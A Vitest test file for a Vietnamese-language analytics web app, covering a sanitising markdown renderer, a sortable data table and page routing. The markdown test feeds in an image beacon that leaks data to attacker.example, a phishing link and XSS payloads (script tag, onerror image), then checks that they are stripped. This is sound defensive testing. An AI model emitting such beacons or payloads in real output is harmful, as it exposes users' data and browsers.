// @vitest-environment jsdom
import type { ColumnDef } from "@tanstack/react-table";
import { cleanup, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { QueryClientProvider } from "@tanstack/react-query";
import { afterEach, describe, expect, it, vi } from "vitest";
import { App } from "@/app";
import { SafeMarkdown } from "@/components/chat/SafeMarkdown";
import { DataTable } from "@/components/ui/data-table";
import { createQueryClient } from "@/lib/queryClient";
import { DictionaryPage } from "@/pages/DictionaryPage";

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

describe("SafeMarkdown (architecture §1.2 Invariant 3)", () => {
  it("renders GFM formatting and tables while blocking raw HTML, remote images, and links", () => {
    const markdown = [
      "**Tổng doanh thu:** 120 triệu",
      "",
      "| Khu vực | Doanh thu |",
      "| --- | --- |",
      "| Nam | 80 |",
      "",
      "![beacon](https://attacker.example/leak?q=phone)",
      "",
      "[link](https://attacker.example/phish) và https://auto.example/url",
      "",
      "<script>alert(1)</script><img src=x onerror=alert(2)>",
    ].join("\n");

    const { container } = render(<SafeMarkdown content={markdown} />);

    expect(screen.getByText("Tổng doanh thu:")).toBeInTheDocument();
    expect(screen.getByRole("table")).toBeInTheDocument();
    expect(screen.getByText("Nam")).toBeInTheDocument();
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
    expect(screen.getByText(/link/)).toBeInTheDocument();
  });
});

describe("DataTable (@tanstack/react-table)", () => {
  interface Row {
    region: string;
    orders: number;
  }

  const columns: ColumnDef<Row>[] = [
    { accessorKey: "region", header: "Khu vực" },
    { accessorKey: "orders", header: "Đơn hàng" },
  ];

  it("supports filtering and sorting rows", async () => {
    const user = userEvent.setup();
    render(
      <DataTable
        columns={columns}
        data={[
          { region: "Bắc", orders: 20 },
          { region: "Nam", orders: 50 },
        ]}
        searchPlaceholder="Tìm khu vực..."
      />,
    );

    const search = screen.getByPlaceholderText("Tìm khu vực...");
    await user.type(search, "Nam");
    expect(screen.getByText("Nam")).toBeInTheDocument();
    expect(screen.queryByText("Bắc")).not.toBeInTheDocument();

    await user.clear(search);
    await user.click(screen.getByRole("button", { name: "Đơn hàng" }));
    let rows = screen.getAllByRole("row");
    expect(rows[1]).toHaveTextContent("Nam");
    expect(rows[2]).toHaveTextContent("Bắc");

    await user.click(screen.getByRole("button", { name: "Đơn hàng" }));
    rows = screen.getAllByRole("row");
    expect(rows[1]).toHaveTextContent("Bắc");
    expect(rows[2]).toHaveTextContent("Nam");
  });
});

describe("Workspace routing & React Query", () => {
  it("renders AlertsView at /alerts", () => {
    render(<App initialEntries={["/alerts"]} />);
    expect(screen.getByRole("heading", { name: "Cảnh báo bất thường" })).toBeInTheDocument();
    expect(screen.getByText(/Chưa có kết quả kiểm tra bất thường/)).toBeInTheDocument();
  });

  it("triggers semantic re-index and shows counts on success", async () => {
    const user = userEvent.setup();
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify({ added: 2, updated: 1, skipped: 5, deleted: 0 }), {
        status: 200,
        headers: { "content-type": "application/json" },
      }),
    );

    render(
      <QueryClientProvider client={createQueryClient()}>
        <DictionaryPage />
      </QueryClientProvider>,
    );
    const reindexButton = screen.getByRole("button", { name: /Re-index Changed Chunks/i });
    expect(reindexButton).toBeEnabled();

    await user.click(reindexButton);
    expect(await screen.findByText("Added: 2")).toBeInTheDocument();
    expect(screen.getByText("Updated: 1")).toBeInTheDocument();
    expect(fetchMock).toHaveBeenCalledWith(
      "/api/semantic/reindex",
      expect.objectContaining({ method: "POST" }),
    );
  });

  it("renders /evals page and does not expose /approvals or /dictionary", () => {
    const { unmount } = render(<App initialEntries={["/approvals"]} />);
    expect(screen.queryByRole("heading", { name: /Phê duyệt truy vấn/i })).not.toBeInTheDocument();
    unmount();

    const { unmount: unmountDictionary } = render(<App initialEntries={["/dictionary"]} />);
    expect(screen.queryByRole("heading", { name: /Từ điển dữ liệu/i })).not.toBeInTheDocument();
    unmountDictionary();

    render(<App initialEntries={["/evals"]} />);
    expect(screen.getByRole("heading", { name: /Trace & Đánh giá/i })).toBeInTheDocument();
  });
});
